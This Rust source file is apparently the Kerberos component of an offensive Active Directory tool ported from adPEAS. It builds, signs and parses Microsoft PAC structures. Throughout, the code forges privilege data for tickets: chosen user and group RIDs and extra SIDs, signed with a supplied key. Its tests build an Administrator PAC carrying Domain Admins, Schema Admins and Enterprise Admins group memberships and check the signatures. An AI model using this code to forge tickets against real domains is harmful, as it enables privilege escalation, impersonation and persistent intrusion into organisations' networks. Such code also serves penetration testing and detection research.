// pac.rs — MS-PAC builder/parser ported from adPEAS Kerberos-PAC.ps1.
//
// Buffer order (Rubeus/Impacket-compatible, as upstream Build-PAC):
//   LOGON_INFO(1), CLIENT_INFO(10), UPN_DNS_INFO(12), ATTRIBUTES_INFO(17),
//   REQUESTOR(18), SERVER_CHECKSUM(6), PRIVSVR_CHECKSUM(7)
// KERB_VALIDATION_INFO uses NDR marshaling identical to upstream
// Build-KerbValidationInfo (synthetic defaults, no -SourceInfo recut fields
// written beyond what the parameters carry — Diamond passes them through).

pub const PAC_LOGON_INFO: u32 = 1;
pub const PAC_SERVER_CHECKSUM: u32 = 6;
pub const PAC_PRIVSVR_CHECKSUM: u32 = 7;
pub const PAC_CLIENT_INFO_TYPE: u32 = 10;
pub const PAC_UPN_DNS_INFO: u32 = 12;
pub const PAC_ATTRIBUTES_INFO: u32 = 17;
pub const PAC_REQUESTOR: u32 = 18;

pub const SE_GROUP_ENABLED: u32 = 0x4;
pub const DEFAULT_GROUP_ATTRIBUTES: u32 = 0x7; // MANDATORY | ENABLED_BY_DEFAULT | ENABLED
pub const USER_NORMAL_ACCOUNT: u32 = 0x10;
pub const NEVER_FILETIME: i64 = 0x7FFF_FFFF_FFFF_FFFF;

fn u16le(v: u16) -> [u8; 2] {
    v.to_le_bytes()
}
fn u32le(v: u32) -> [u8; 4] {
    v.to_le_bytes()
}
fn i64le(v: i64) -> [u8; 8] {
    v.to_le_bytes()
}

pub fn filetime_from_unix(unix: i64) -> i64 {
    (unix + 11_644_473_600) * 10_000_000
}

pub fn now_unix() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn utf16le(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect()
}

/// RPC_UNICODE_STRING fixed part (Length, MaximumLength, PointerId).
fn unicode_string_rpc(value: &str, ptr_id: u32) -> Vec<u8> {
    let bytes = utf16le(value);
    let mut out = Vec::new();
    if bytes.is_empty() {
        out.extend_from_slice(&u16le(0));
        out.extend_from_slice(&u16le(0));
        out.extend_from_slice(&u32le(ptr_id));
        return out;
    }
    out.extend_from_slice(&u16le(bytes.len() as u16));
    out.extend_from_slice(&u16le((bytes.len() + 2) as u16));
    out.extend_from_slice(&u32le(ptr_id));
    out
}

/// NDR conformant varying array for a Unicode string (+4-byte alignment pad).
fn unicode_string_data(value: &str) -> Vec<u8> {
    let chars: Vec<u16> = value.encode_utf16().collect();
    let mut out = Vec::new();
    let max_count = if chars.is_empty() { 0 } else { chars.len() as u32 + 1 };
    out.extend_from_slice(&u32le(max_count));
    out.extend_from_slice(&u32le(0));
    out.extend_from_slice(&u32le(chars.len() as u32));
    out.extend_from_slice(&utf16le(value));
    let total = 12 + chars.len() * 2;
    let pad = (4 - (total % 4)) % 4;
    out.extend_from_slice(&vec![0u8; pad]);
    out
}

pub fn sid_from_string(s: &str) -> Option<Vec<u8>> {
    let parts: Vec<&str> = s.split('-').collect();
    if parts.len() < 4 || parts[0] != "S" {
        return None;
    }
    let rev: u8 = parts[1].parse().ok()?;
    let authority: u64 = parts[2].parse().ok()?;
    let subs: Vec<u32> = parts[3..].iter().map(|p| p.parse::<u32>()).collect::<Result<_, _>>().ok()?;
    let mut out = Vec::new();
    out.push(rev);
    out.push(subs.len() as u8);
    out.extend_from_slice(&authority.to_be_bytes()[2..]);
    for v in subs {
        out.extend_from_slice(&v.to_le_bytes());
    }
    Some(out)
}

/// NDR SID: MaximumCount (u32) + SID bytes (upstream Write-SIDNDR).
fn sid_ndr(sid: &str) -> Vec<u8> {
    match sid_from_string(sid) {
        Some(b) => {
            let mut out = u32le(b[1] as u32).to_vec();
            out.extend_from_slice(&b);
            out
        }
        None => Vec::new(),
    }
}

fn group_membership(rid: u32, attrs: u32) -> Vec<u8> {
    let mut out = u32le(rid).to_vec();
    out.extend_from_slice(&u32le(attrs));
    out
}

fn sid_and_attributes(ptr_id: u32, attrs: u32) -> Vec<u8> {
    let mut out = u32le(ptr_id).to_vec();
    out.extend_from_slice(&u32le(attrs));
    out
}

#[derive(Debug, Clone)]
pub struct PacParams {
    pub user_name: String,
    pub domain_netbios: String, // e.g. CONTOSO (uppercased by builder)
    pub dns_domain: String,     // e.g. contoso.com
    pub domain_sid: String,
    pub user_rid: u32,
    pub primary_group_rid: u32,
    pub group_rids: Vec<u32>,
    pub group_attrs: Vec<u32>, // parallel to group_rids; empty = default 7
    pub extra_sids: Vec<String>,
    pub logon_time_unix: i64,
    pub auth_time_unix: i64, // truncated to seconds by caller
    pub user_account_control: u32,
    // recut source fields (Diamond); empty/NEVER when synthetic
    pub full_name: String,
    pub logon_script: String,
    pub profile_path: String,
    pub home_directory: String,
    pub home_directory_drive: String,
    pub logon_server: String,
    pub logon_count: u16,
    pub bad_password_count: u16,
    pub logoff_time_raw: i64,
    pub kickoff_time_raw: i64,
    pub pwd_last_set_raw: i64,
    pub pwd_can_change_raw: i64,
    pub pwd_must_change_raw: i64,
}

impl PacParams {
    pub fn synthetic(user: &str, domain_netbios: &str, dns: &str, sid: &str, rid: u32, groups: Vec<u32>, auth_unix: i64) -> Self {
        PacParams {
            user_name: user.to_string(),
            domain_netbios: domain_netbios.to_string(),
            dns_domain: dns.to_string(),
            domain_sid: sid.to_string(),
            user_rid: rid,
            primary_group_rid: 513,
            group_rids: groups,
            group_attrs: Vec::new(),
            extra_sids: Vec::new(),
            logon_time_unix: auth_unix,
            auth_time_unix: auth_unix,
            user_account_control: USER_NORMAL_ACCOUNT,
            full_name: String::new(),
            logon_script: String::new(),
            profile_path: String::new(),
            home_directory: String::new(),
            home_directory_drive: String::new(),
            logon_server: String::new(),
            logon_count: 0,
            bad_password_count: 0,
            logoff_time_raw: NEVER_FILETIME,
            kickoff_time_raw: NEVER_FILETIME,
            pwd_last_set_raw: NEVER_FILETIME,
            pwd_can_change_raw: NEVER_FILETIME,
            pwd_must_change_raw: NEVER_FILETIME,
        }
    }
}

fn build_kerb_validation_info(p: &PacParams) -> Vec<u8> {
    let mut ptr_id: u32 = 0x0002_0004;
    let step = 4u32;
    let mut alloc = |ptr_id: &mut u32| -> u32 {
        let v = *ptr_id;
        *ptr_id += step;
        v
    };

    // Fixed part in upstream order.
    let mut fixed: Vec<u8> = Vec::new();
    for t in [
        filetime_from_unix(p.logon_time_unix),
        p.logoff_time_raw,
        p.kickoff_time_raw,
        p.pwd_last_set_raw,
        p.pwd_can_change_raw,
        p.pwd_must_change_raw,
    ] {
        fixed.extend_from_slice(&i64le(t));
    }
    let ptr_effective = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.user_name, ptr_effective));
    let ptr_full = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.full_name, ptr_full));
    let ptr_script = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.logon_script, ptr_script));
    let ptr_profile = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.profile_path, ptr_profile));
    let ptr_home = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.home_directory, ptr_home));
    let ptr_home_drive = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.home_directory_drive, ptr_home_drive));

    fixed.extend_from_slice(&u16le(p.logon_count));
    fixed.extend_from_slice(&u16le(p.bad_password_count));
    fixed.extend_from_slice(&u32le(p.user_rid));
    fixed.extend_from_slice(&u32le(p.primary_group_rid));
    fixed.extend_from_slice(&u32le(p.group_rids.len() as u32));
    let ptr_groups = if p.group_rids.is_empty() { 0 } else { alloc(&mut ptr_id) };
    fixed.extend_from_slice(&u32le(ptr_groups));
    let user_flags = if p.extra_sids.is_empty() { 0 } else { 0x20 };
    fixed.extend_from_slice(&u32le(user_flags));
    fixed.extend_from_slice(&[0u8; 16]); // UserSessionKey
    let ptr_logon_server = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.logon_server, ptr_logon_server));
    let ptr_logon_domain = alloc(&mut ptr_id);
    fixed.extend_from_slice(&unicode_string_rpc(&p.domain_netbios.to_uppercase(), ptr_logon_domain));
    let ptr_domain_sid = alloc(&mut ptr_id);
    fixed.extend_from_slice(&u32le(ptr_domain_sid));
    fixed.extend_from_slice(&u32le(0)); // Reserved1
    fixed.extend_from_slice(&u32le(0));
    fixed.extend_from_slice(&u32le(p.user_account_control));
    fixed.extend_from_slice(&u32le(0)); // SubAuthStatus
    fixed.extend_from_slice(&i64le(0)); // LastSuccessfulILogon
    fixed.extend_from_slice(&i64le(0)); // LastFailedILogon
    fixed.extend_from_slice(&u32le(0)); // FailedILogonCount
    fixed.extend_from_slice(&u32le(0)); // Reserved3
    fixed.extend_from_slice(&u32le(p.extra_sids.len() as u32));
    let ptr_extra = alloc(&mut ptr_id);
    fixed.extend_from_slice(&u32le(ptr_extra));
    fixed.extend_from_slice(&u32le(0)); // ResourceGroupDomainSid (null)
    fixed.extend_from_slice(&u32le(0)); // ResourceGroupCount
    fixed.extend_from_slice(&u32le(0)); // ResourceGroupIds (null)

    // Referent data in pointer-declaration order.
    let mut referent: Vec<u8> = Vec::new();
    referent.extend_from_slice(&unicode_string_data(&p.user_name));
    referent.extend_from_slice(&unicode_string_data(&p.full_name));
    referent.extend_from_slice(&unicode_string_data(&p.logon_script));
    referent.extend_from_slice(&unicode_string_data(&p.profile_path));
    referent.extend_from_slice(&unicode_string_data(&p.home_directory));
    referent.extend_from_slice(&unicode_string_data(&p.home_directory_drive));
    if !p.group_rids.is_empty() {
        referent.extend_from_slice(&u32le(p.group_rids.len() as u32));
        for (i, rid) in p.group_rids.iter().enumerate() {
            let attrs = p.group_attrs.get(i).copied().unwrap_or(DEFAULT_GROUP_ATTRIBUTES);
            referent.extend_from_slice(&group_membership(*rid, attrs));
        }
    }
    referent.extend_from_slice(&unicode_string_data(&p.logon_server));
    referent.extend_from_slice(&unicode_string_data(&p.domain_netbios.to_uppercase()));
    referent.extend_from_slice(&sid_ndr(&p.domain_sid));
    if p.extra_sids.is_empty() {
        referent.extend_from_slice(&[0u8; 8]);
    } else {
        referent.extend_from_slice(&u32le(p.extra_sids.len() as u32));
        let mut sid_ptr = ptr_id;
        for _ in &p.extra_sids {
            referent.extend_from_slice(&sid_and_attributes(sid_ptr, DEFAULT_GROUP_ATTRIBUTES));
            sid_ptr += step;
        }
        for s in &p.extra_sids {
            referent.extend_from_slice(&sid_ndr(s));
        }
    }

    let mut payload = fixed;
    payload.extend_from_slice(&referent);

    // NDR header (20 bytes) with patched ObjectBufferLength.
    let mut header = Vec::with_capacity(20);
    header.push(0x01); // version
    header.push(0x10); // little-endian
    header.extend_from_slice(&u16le(8));
    header.extend_from_slice(&[0xCC, 0xCC, 0xCC, 0xCC]);
    header.extend_from_slice(&u32le((payload.len() + 4) as u32));
    header.extend_from_slice(&[0u8; 4]);
    header.extend_from_slice(&u32le(0x0002_0000));

    let mut out = header;
    out.extend_from_slice(&payload);
    out
}

fn build_client_info(name: &str, auth_unix: i64) -> Vec<u8> {
    let mut out = i64le(filetime_from_unix(auth_unix)).to_vec();
    let nb = utf16le(name);
    out.extend_from_slice(&u16le(nb.len() as u16));
    out.extend_from_slice(&nb);
    out
}

fn build_upn_dns_info(user: &str, dns_domain: &str) -> Vec<u8> {
    let upn = format!("{}@{}", user, dns_domain.to_lowercase());
    let upn_bytes = utf16le(&upn);
    let dns_bytes = utf16le(&dns_domain.to_uppercase());
    let header_size = 16usize;
    let upn_off = header_size;
    let dns_off = upn_off + upn_bytes.len();
    let mut out = Vec::new();
    out.extend_from_slice(&u16le(upn_bytes.len() as u16));
    out.extend_from_slice(&u16le(upn_off as u16));
    out.extend_from_slice(&u16le(dns_bytes.len() as u16));
    out.extend_from_slice(&u16le(dns_off as u16));
    out.extend_from_slice(&u32le(1)); // UPN_CONSTRUCTED
    out.extend_from_slice(&[0u8; 4]);
    out.extend_from_slice(&upn_bytes);
    out.extend_from_slice(&dns_bytes);
    out
}

fn build_attributes_info() -> Vec<u8> {
    let mut out = u32le(2).to_vec();
    out.extend_from_slice(&u32le(1)); // PAC_WAS_REQUESTED
    out
}

fn build_requestor(domain_sid: &str, rid: u32) -> Option<Vec<u8>> {
    let mut sid = sid_from_string(domain_sid)?;
    // append RID subauthority
    let count_idx = 1;
    sid[count_idx] += 1;
    sid.extend_from_slice(&rid.to_le_bytes());
    Some(sid)
}

fn sig_buffer(sig_type: i32, sig_len: usize) -> Vec<u8> {
    let mut out = (sig_type as u32).to_le_bytes().to_vec();
    out.extend_from_slice(&vec![0u8; sig_len]);
    out
}

pub fn sig_params(etype: i64) -> (i32, usize) {
    match etype {
        17 => (15, 12),
        18 => (16, 12),
        _ => (-138, 16),
    }
}

fn align8(n: usize) -> usize {
    (n + 7) / 8 * 8
}

pub struct BuiltPac {
    pub data: Vec<u8>,
    pub server_sig_offset: usize,
    pub kdc_sig_offset: usize,
}

/// Build the 7-buffer PAC (signatures zeroed; call complete_signatures next).
pub fn build_pac(p: &PacParams, etype: i64) -> Option<BuiltPac> {
    let validation = build_kerb_validation_info(p);
    let client_info = build_client_info(&p.user_name, p.auth_time_unix);
    let upn_dns = build_upn_dns_info(&p.user_name, &p.dns_domain);
    let attributes = build_attributes_info();
    let requestor = build_requestor(&p.domain_sid, p.user_rid)?;
    let (sig_type, sig_len) = sig_params(etype);
    let server_sig = sig_buffer(sig_type, sig_len);
    let kdc_sig = sig_buffer(sig_type, sig_len);

    let buffers: [(u32, &Vec<u8>); 7] = [
        (PAC_LOGON_INFO, &validation),
        (PAC_CLIENT_INFO_TYPE, &client_info),
        (PAC_UPN_DNS_INFO, &upn_dns),
        (PAC_ATTRIBUTES_INFO, &attributes),
        (PAC_REQUESTOR, &requestor),
        (PAC_SERVER_CHECKSUM, &server_sig),
        (PAC_PRIVSVR_CHECKSUM, &kdc_sig),
    ];
    let header_size = 8 + 7 * 16;
    let mut offsets = Vec::with_capacity(7);
    let mut cur = header_size;
    for (_, b) in &buffers {
        offsets.push(cur);
        cur += align8(b.len());
    }
    let mut pac = Vec::with_capacity(cur);
    pac.extend_from_slice(&u32le(7));
    pac.extend_from_slice(&u32le(0));
    for ((t, b), off) in buffers.iter().zip(offsets.iter()) {
        pac.extend_from_slice(&u32le(*t));
        pac.extend_from_slice(&u32le(b.len() as u32));
        pac.extend_from_slice(&(*off as u64).to_le_bytes());
    }
    let mut server_sig_offset = 0;
    let mut kdc_sig_offset = 0;
    for ((t, b), off) in buffers.iter().zip(offsets.iter()) {
        debug_assert_eq!(pac.len(), *off);
        if *t == PAC_SERVER_CHECKSUM {
            server_sig_offset = pac.len() + 4;
        }
        if *t == PAC_PRIVSVR_CHECKSUM {
            kdc_sig_offset = pac.len() + 4;
        }
        pac.extend_from_slice(b);
        let padded = align8(b.len());
        pac.resize(pac.len() + (padded - b.len()), 0);
    }
    Some(BuiltPac { data: pac, server_sig_offset, kdc_sig_offset })
}

/// Kerberos checksum (MS-PAC 2.8, usage 17):
/// RC4: HMAC-MD5(HMAC-MD5(key, LE32(usage)), data) — 16 bytes.
/// AES: HMAC-SHA1-96(DK(key, usage|0x99), data)[..12] — 12 bytes.
pub fn pac_checksum(key: &[u8], data: &[u8], etype: i64) -> Vec<u8> {
    match etype {
        17 | 18 => crate::aes::kerberos_aes_checksum(key, 17, data),
        _ => {
            let k16: [u8; 16] = key[..16].try_into().unwrap_or([0u8; 16]);
            let derived = bloodyad::ntlm::hmac_md5(&k16, &17u32.to_le_bytes());
            bloodyad::ntlm::hmac_md5(&derived, data).to_vec()
        }
    }
}

/// Insert server + KDC signatures (upstream Complete-PACSignatures).
pub fn complete_signatures(pac: &mut [u8], server_off: usize, kdc_off: usize, key: &[u8], etype: i64) {
    let (_, sig_len) = sig_params(etype);
    let server = pac_checksum(key, pac, etype);
    pac[server_off..server_off + sig_len].copy_from_slice(&server[..sig_len]);
    let kdc = pac_checksum(key, &server[..sig_len.min(server.len())], etype);
    pac[kdc_off..kdc_off + sig_len].copy_from_slice(&kdc[..sig_len]);
}

// ---------- PAC reading (for Diamond) ----------

#[derive(Debug, Clone, Default)]
pub struct ParsedPac {
    pub user_name: String,
    pub domain_sid: String,
    pub user_rid: u32,
    pub primary_group_rid: u32,
    pub group_rids: Vec<u32>,
    pub group_attrs: Vec<u32>,
    pub user_account_control: u32,
    pub full_name: String,
    pub logon_script: String,
    pub profile_path: String,
    pub home_directory: String,
    pub home_directory_drive: String,
    pub logon_server: String,
    pub logon_domain_name: String,
    pub logon_count: u16,
    pub bad_password_count: u16,
    pub logoff_raw: i64,
    pub kickoff_raw: i64,
    pub pwd_last_set_raw: i64,
    pub pwd_can_change_raw: i64,
    pub pwd_must_change_raw: i64,
    pub extra_sids: Vec<String>,
}

struct Cursor<'a> {
    b: &'a [u8],
    p: usize,
}
impl<'a> Cursor<'a> {
    fn u16(&mut self) -> u16 {
        let v = u16::from_le_bytes([self.b[self.p], self.b[self.p + 1]]);
        self.p += 2;
        v
    }
    fn u32(&mut self) -> u32 {
        let v = u32::from_le_bytes([self.b[self.p], self.b[self.p + 1], self.b[self.p + 2], self.b[self.p + 3]]);
        self.p += 4;
        v
    }
    fn i64(&mut self) -> i64 {
        let mut a = [0u8; 8];
        a.copy_from_slice(&self.b[self.p..self.p + 8]);
        self.p += 8;
        i64::from_le_bytes(a)
    }
    fn skip(&mut self, n: usize) {
        self.p += n;
    }
    fn rpc_string_fixed(&mut self) {
        self.skip(8);
    }
    fn ndr_string_data(&mut self) -> String {
        let _max = self.u32();
        let _off = self.u32();
        let actual = self.u32() as usize;
        let mut units = Vec::with_capacity(actual);
        for _ in 0..actual {
            units.push(u16::from_le_bytes([self.b[self.p], self.b[self.p + 1]]));
            self.p += 2;
        }
        let total = 12 + actual * 2;
        let pad = (4 - (total % 4)) % 4;
        self.p += pad;
        String::from_utf16_lossy(&units)
    }
    fn sid_ndr(&mut self) -> String {
        let count = self.u32() as usize;
        let start = self.p;
        // SID: rev(1) count(1) authority(6) subs(4*count)
        let total = 8 + count * 4;
        let bytes = &self.b[start..start + total];
        self.p += total;
        sid_bytes_to_string(bytes)
    }
}

pub fn sid_bytes_to_string(b: &[u8]) -> String {
    if b.len() < 8 {
        return String::new();
    }
    let rev = b[0];
    let count = b[1] as usize;
    let mut auth: u64 = 0;
    for &x in &b[2..8] {
        auth = (auth << 8) | x as u64;
    }
    let mut s = format!("S-{}-{}", rev, auth);
    for i in 0..count {
        let o = 8 + i * 4;
        if o + 4 > b.len() {
            break;
        }
        s.push_str(&format!("-{}", u32::from_le_bytes([b[o], b[o + 1], b[o + 2], b[o + 3]])));
    }
    s
}

/// Parse the LOGON_INFO buffer of a PAC into ParsedPac (upstream Read-PAC subset).
pub fn parse_logon_info(buf: &[u8]) -> Option<ParsedPac> {
    let mut c = Cursor { b: buf, p: 0 };
    // NDR header: 20 bytes (1+1+2+4 +4+4 +4)
    c.skip(20);
    let mut out = ParsedPac::default();
    let _logon = c.i64();
    out.logoff_raw = c.i64();
    out.kickoff_raw = c.i64();
    out.pwd_last_set_raw = c.i64();
    out.pwd_can_change_raw = c.i64();
    out.pwd_must_change_raw = c.i64();
    c.rpc_string_fixed(); // EffectiveName
    c.rpc_string_fixed(); // FullName
    c.rpc_string_fixed(); // LogonScript
    c.rpc_string_fixed(); // ProfilePath
    c.rpc_string_fixed(); // HomeDirectory
    c.rpc_string_fixed(); // HomeDirectoryDrive
    out.logon_count = c.u16();
    out.bad_password_count = c.u16();
    out.user_rid = c.u32();
    out.primary_group_rid = c.u32();
    let group_count = c.u32() as usize;
    let group_ptr = c.u32();
    let _user_flags = c.u32();
    c.skip(16); // session key
    c.rpc_string_fixed(); // LogonServer
    c.rpc_string_fixed(); // LogonDomainName
    c.rpc_string_fixed(); // LogonDomainId pointer field (8 bytes total handled: ptr only 4!)
    // NOTE: LogonDomainId is a single u32 in fixed part; the skip above over-read by 4.
    c.p -= 4;
    c.skip(8); // Reserved1
    out.user_account_control = c.u32();
    c.skip(4); // SubAuthStatus
    c.skip(8); // LastSuccessfulILogon
    c.skip(8); // LastFailedILogon
    c.skip(4); // FailedILogonCount
    c.skip(4); // Reserved3
    // Referent data begins here - but fixed part continues: SidCount, ExtraSids ptr, 3 reserved u32.
    // We already are within fixed part; read sequentially:
    let _sid_count_pos = c.p;
    let sid_count = c.u32() as usize;
    let _extra_ptr = c.u32();
    c.skip(4); // ResourceGroupDomainSid
    c.skip(4); // ResourceGroupCount
    c.skip(4); // ResourceGroupIds
    let _ = group_ptr;
    // Referent data:
    out.user_name = c.ndr_string_data();
    out.full_name = c.ndr_string_data();
    out.logon_script = c.ndr_string_data();
    out.profile_path = c.ndr_string_data();
    out.home_directory = c.ndr_string_data();
    out.home_directory_drive = c.ndr_string_data();
    if group_count > 0 {
        let _max = c.u32();
        for _ in 0..group_count {
            let rid = c.u32();
            let attrs = c.u32();
            out.group_rids.push(rid);
            out.group_attrs.push(attrs);
        }
    }
    out.logon_server = c.ndr_string_data();
    out.logon_domain_name = c.ndr_string_data();
    out.domain_sid = c.sid_ndr();
    if sid_count > 0 {
        let _max = c.u32();
        for _ in 0..sid_count {
            c.skip(8); // ptr + attrs
        }
        for _ in 0..sid_count {
            out.extra_sids.push(c.sid_ndr());
        }
    }
    Some(out)
}

/// Extract the LOGON_INFO buffer from a PAC.
pub fn extract_logon_info(pac: &[u8]) -> Option<&[u8]> {
    if pac.len() < 8 {
        return None;
    }
    let count = u32::from_le_bytes([pac[0], pac[1], pac[2], pac[3]]) as usize;
    for i in 0..count {
        let o = 8 + i * 16;
        if o + 16 > pac.len() {
            return None;
        }
        let t = u32::from_le_bytes([pac[o], pac[o + 1], pac[o + 2], pac[o + 3]]);
        let size = u32::from_le_bytes([pac[o + 4], pac[o + 5], pac[o + 6], pac[o + 7]]) as usize;
        let off = u64::from_le_bytes(pac[o + 8..o + 16].try_into().ok()?) as usize;
        if t == PAC_LOGON_INFO && off + size <= pac.len() {
            return Some(&pac[off..off + size]);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn params() -> PacParams {
        let now = 1_700_000_000;
        PacParams::synthetic(
            "Administrator",
            "LAB",
            "lab.local",
            "S-1-5-21-100-200-300",
            500,
            vec![512, 513, 518, 519, 520],
            now,
        )
    }

    #[test]
    fn build_and_parse_logon_info() {
        let p = params();
        let built = build_pac(&p, 23).unwrap();
        let li = extract_logon_info(&built.data).unwrap();
        let parsed = parse_logon_info(li).unwrap();
        assert_eq!(parsed.user_name, "Administrator");
        assert_eq!(parsed.user_rid, 500);
        assert_eq!(parsed.primary_group_rid, 513);
        assert_eq!(parsed.group_rids, vec![512, 513, 518, 519, 520]);
        assert_eq!(parsed.group_attrs, vec![7; 5]);
        assert_eq!(parsed.domain_sid, "S-1-5-21-100-200-300");
        assert_eq!(parsed.logon_domain_name, "LAB");
        assert_eq!(parsed.kickoff_raw, NEVER_FILETIME);
    }

    #[test]
    fn signatures_verify() {
        let p = params();
        let mut built = build_pac(&p, 23).unwrap();
        let key = [0x42u8; 16];
        complete_signatures(&mut built.data, built.server_sig_offset, built.kdc_sig_offset, &key, 23);
        // server sig must recompute over the pac with both sigs zeroed
        let mut copy = built.data.clone();
        for i in 0..16 {
            copy[built.server_sig_offset + i] = 0;
            copy[built.kdc_sig_offset + i] = 0;
        }
        let expect = pac_checksum(&key, &copy, 23);
        assert_eq!(&built.data[built.server_sig_offset..built.server_sig_offset + 16], &expect[..]);
        let server_sig: Vec<u8> = built.data[built.server_sig_offset..built.server_sig_offset + 16].to_vec();
        let expect_kdc = pac_checksum(&key, &server_sig, 23);
        assert_eq!(&built.data[built.kdc_sig_offset..built.kdc_sig_offset + 16], &expect_kdc[..]);
    }

    #[test]
    fn pac_layout() {
        let built = build_pac(&params(), 23).unwrap();
        // header: cBuffers=7, version=0
        assert_eq!(u32::from_le_bytes(built.data[0..4].try_into().unwrap()), 7);
        assert_eq!(u32::from_le_bytes(built.data[4..8].try_into().unwrap()), 0);
        // first buffer type=1 at offset 120
        assert_eq!(u32::from_le_bytes(built.data[8..12].try_into().unwrap()), 1);
        assert_eq!(u64::from_le_bytes(built.data[16..24].try_into().unwrap()), 120);
    }

    #[test]
    fn requestor_sid() {
        let sid = build_requestor("S-1-5-21-100-200-300", 500).unwrap();
        assert_eq!(sid_bytes_to_string(&sid), "S-1-5-21-100-200-300-500");
    }
}
